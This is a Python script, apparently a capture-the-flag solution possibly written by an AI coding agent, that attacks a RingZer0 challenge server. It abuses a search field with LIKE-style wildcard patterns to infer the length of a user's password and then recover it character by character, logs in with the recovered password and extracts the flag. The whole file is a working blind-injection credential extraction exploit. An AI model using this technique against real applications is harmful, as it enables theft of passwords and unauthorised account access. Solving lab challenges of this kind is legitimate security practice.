#!/usr/bin/env python3
import html
import re
import string
import sys
import time
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10358/"
ORG = "The Rabbit Hole Farm"
ALPHABET = string.ascii_lowercase + string.digits + "-"


def clean(s):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", html.unescape(s))).strip()


def names_for(pattern):
    body = urllib.parse.urlencode({"search": "search", "user##password": pattern}).encode()
    for _ in range(3):
        try:
            req = urllib.request.Request(
                BASE,
                data=body,
                headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-password-positional/1.0"},
            )
            with urllib.request.urlopen(req, timeout=12) as r:
                text = r.read().decode("utf-8", "replace")
            return [clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]
        except Exception:
            time.sleep(0.5)
    raise RuntimeError(f"request failed for pattern={pattern!r}")


def main():
    lengths = []
    for n in range(1, 41):
        ns = names_for("_" * n)
        if ORG in ns:
            lengths.append(n)
        print(f"length_test n={n} hit={ORG in ns} count={len(ns)}", flush=True)
    if not lengths:
        print("NO_PASSWORD_LENGTH_HIT")
        return 1
    length = max(lengths)
    print(f"PASSWORD_LENGTH {length}", flush=True)
    prefix = ""
    for pos in range(length):
        hits = []
        for ch in ALPHABET:
            pat = prefix + ch + "_" * (length - pos - 1)
            if ORG in names_for(pat):
                hits.append(ch)
        print(f"password pos={pos} prefix={prefix!r} hits={hits}", flush=True)
        if len(hits) != 1:
            print(f"AMBIGUOUS prefix={prefix!r} hits={hits}")
            return 2
        prefix += hits[0]
    print(f"PASSWORD {prefix}", flush=True)
    body = urllib.parse.urlencode({"login": "login", "user##login": "acaroll", "user##password": prefix}).encode()
    req = urllib.request.Request(BASE, data=body, headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-password-positional/1.0"})
    with urllib.request.urlopen(req, timeout=12) as r:
        text = r.read().decode("utf-8", "replace")
    c = clean(text)
    flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
    print(f"LOGIN invalid={'Invalid credentials' in c} flags={flags}")
    print(c[:1200])


if __name__ == "__main__":
    sys.exit(main())
